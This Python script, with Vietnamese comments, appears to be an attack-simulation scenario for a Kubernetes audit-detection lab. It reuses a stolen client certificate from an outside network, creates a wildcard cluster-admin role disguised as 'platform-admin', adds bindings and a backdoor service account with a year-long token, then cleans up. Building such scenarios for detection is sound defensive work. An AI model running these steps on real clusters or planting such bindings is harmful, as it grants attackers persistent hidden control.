#!/usr/bin/env python3
"""S5 — Lạm dụng tài khoản hợp lệ bị đánh cắp + thiết lập persistence
(mục 7, kịch bản 5).

Actor dùng LẠI chứng chỉ X.509 hợp lệ của bob-ops (chẳng hạn rò rỉ từ máy
laptop bị nhiễm) nhưng gửi request từ mạng lab-ext (mô phỏng attacker ở bên
ngoài VPS, không phải từ container persona bob-ops thật trên lab-users) và
ở ngoài giờ hành chính — hai điểm lệch hành vi so với cách bob-ops dùng
chứng chỉ của mình hàng ngày (giờ hành chính, từ lab-users) chính là tín
hiệu bất thường cần phát hiện, KHÔNG phải vì request bản thân nó "nguy
hiểm". Sau khi vào được, attacker tạo một ClusterRole/ClusterRoleBinding
~cluster-admin (đặt tên hợp lý "platform-admin", không phải "attacker-*",
mục 7.2) và một ServiceAccount + token riêng để duy trì quyền truy cập
ngay cả khi chứng chỉ của bob bị thu hồi (persistence).

MITRE ATT&CK for Containers: T1078.004 (Valid Accounts: Cloud Accounts),
T1098 (Account Manipulation, dùng cho việc tạo SA/binding backdoor).

Chạy: python3 s5_valid_account_abuse.py [--bob-kubeconfig PATH] [--force]
(--force bỏ qua cảnh báo khi KHÔNG chạy vào giờ off-hours thật)
"""
import argparse
import os
import tempfile
import time

from common import RunManifest, is_off_hours, rewrite_server, run_kubectl

BOB_KUBECONFIG_DEFAULT = "/srv/k8s-audit/kc/bob"
LAB_EXT_APISERVER = os.environ.get("ATTACK_EXT_APISERVER", "https://10.88.0.2:6443")
SOURCE_IP = os.environ.get("ATTACK_EXT_SOURCE_IP", "10.88.0.10")
BACKDOOR_SA = "svc-deploy-helper"
BACKDOOR_NS = "gitops"
ADMIN_ROLE = "platform-admin"
ADMIN_BINDING = "platform-admin-binding"


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--bob-kubeconfig", default=BOB_KUBECONFIG_DEFAULT)
    ap.add_argument("--force", action="store_true", help="chạy ngay cả khi hiện không phải off-hours thật")
    args = ap.parse_args()

    if not is_off_hours() and not args.force:
        print("CẢNH BÁO: hiện KHÔNG phải off-hours thật (giờ hành chính UTC+7). "
              "Kịch bản S5 nên chạy ngoài giờ để có biến thể timing=off-hours thật. "
              "Dùng --force để chạy ngay vẫn được (manifest sẽ ghi timing đúng thực tế).")
        return

    with tempfile.TemporaryDirectory() as work:
        attacker_kc = rewrite_server(args.bob_kubeconfig, LAB_EXT_APISERVER, f"{work}/bob-via-ext")

        m = RunManifest(
            "s5-valid-account-abuse", ["T1078.004", "T1098"],
            actor="bob-ops(stolen-cert,lab-ext)", source_ip=SOURCE_IP, speed="normal",
        )
        m.mark("detonate_start")

        m.run(attacker_kc, ["auth", "can-i", "--list"])
        time.sleep(1)
        m.run(attacker_kc, ["get", "clusterrolebindings"])
        time.sleep(1)

        role_yaml = f"""apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: {ADMIN_ROLE}
rules:
- apiGroups: ["*"]
  resources: ["*"]
  verbs: ["*"]
- nonResourceURLs: ["*"]
  verbs: ["*"]
"""
        m.run(attacker_kc, ["apply", "-f", "-"], objects=[f"clusterrole/{ADMIN_ROLE}"], input_text=role_yaml)
        time.sleep(1)

        m.run(
            attacker_kc,
            ["create", "clusterrolebinding", ADMIN_BINDING, f"--clusterrole={ADMIN_ROLE}", "--user=bob"],
            objects=[f"clusterrolebinding/{ADMIN_BINDING}"],
        )
        time.sleep(1)

        m.run(attacker_kc, ["create", "serviceaccount", BACKDOOR_SA, "-n", BACKDOOR_NS],
              objects=[f"serviceaccount/{BACKDOOR_SA}"])
        time.sleep(1)
        m.run(
            attacker_kc,
            ["create", "clusterrolebinding", f"{ADMIN_BINDING}-sa", f"--clusterrole={ADMIN_ROLE}",
             f"--serviceaccount={BACKDOOR_NS}:{BACKDOOR_SA}"],
            objects=[f"clusterrolebinding/{ADMIN_BINDING}-sa"],
        )
        time.sleep(1)
        m.run(attacker_kc, ["create", "token", BACKDOOR_SA, "-n", BACKDOOR_NS, "--duration=8760h"])

        m.mark("detonate_end")

        m.mark("cleanup_start")
        m.run(attacker_kc, ["delete", "clusterrolebinding", ADMIN_BINDING, f"{ADMIN_BINDING}-sa", "--ignore-not-found"])
        m.run(attacker_kc, ["delete", "clusterrole", ADMIN_ROLE, "--ignore-not-found"])
        m.run(attacker_kc, ["delete", "serviceaccount", BACKDOOR_SA, "-n", BACKDOOR_NS, "--ignore-not-found"])
        m.mark("cleanup_end")
        m.save()


if __name__ == "__main__":
    main()
